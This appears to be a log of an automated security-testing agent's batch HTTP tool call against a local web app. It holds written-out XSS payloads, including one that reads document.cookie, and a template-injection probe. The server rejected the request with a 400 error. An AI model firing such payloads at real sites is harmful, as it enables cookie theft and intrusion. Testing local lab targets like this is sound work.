# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-6-4
- **Call ID**: 3JTqHVzTlxk2CyvrEHtNvTUc4RG

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:5003
concurrent: 4
delay-seconds: 0
https: auto
max-body-size: 2048
method: GET
paths: \n/employee/login?username=<script>alert(1)</script>\n/admin/login?username=\"><img src=x onerror=alert(document.cookie)>\n/employee/login?message={{7*7}}\n/admin/login?error=\"><svg onload=alert(1)>\n
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 4, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/employee/login?username=<script>alert(1)</script>\n/admin/login?username=\"><img src=x onerror=alert(document.cookie)>\n/employee/login?message={{7*7}}\n/admin/login?error=\"><svg onload=alert(1)>\n -> Status: 400, Size: 744 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3197796650.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/employee/login?username=<script>alert(1)</script>\n/admin/login?username=\"><img src=x onerror=alert(document.cookie)>\n/employee/login?message={{7*7}}\n/admin/login?error=\"><svg onload=alert(1)>\n
Status: 400
Size: 744 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad request syntax ('GET /%5Cn/employee/login?username=<script>alert(1)</script>\\n/admin/login?username=\\"><img src=x onerror=alert(document.cookie)>\\n/employee/login?message={{7*7}}\\n/admin/login?error=\\"><svg onload=alert(1)>\\n HTTP/1.1')
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:35:18 GMT
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 744

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN"
        "http://www.w3.org/TR/html4/strict.dtd">
<html>
    <head>
        <meta http-equiv="Content-Type" content="text/html;charset=utf-8">
        <title>Error response</title>
    </head>
    <body>
        <h1>Error response</h1>
        <p>Error code: 400</p>
        <p>Message: Bad request syntax ('GET /%5Cn/employee/login?username=&lt;script&gt;alert(1)&lt;/script&gt;\\n/admin/login?username=\\"&gt;&lt;img src=x onerror=alert(document.cookie)&gt;\\n/employee/login?message={{7*7}}\\n/admin/login?error=\\"&gt;&lt;svg onload=alert(1)&gt;\\n HTTP/1.1').</p>
        <p>Error code explanation: HTTPStatus.BAD_REQUEST - Bad request syntax or unsupported method.</p>
    </body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/employee/login?username=<script>alert(1)</...   400      744       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
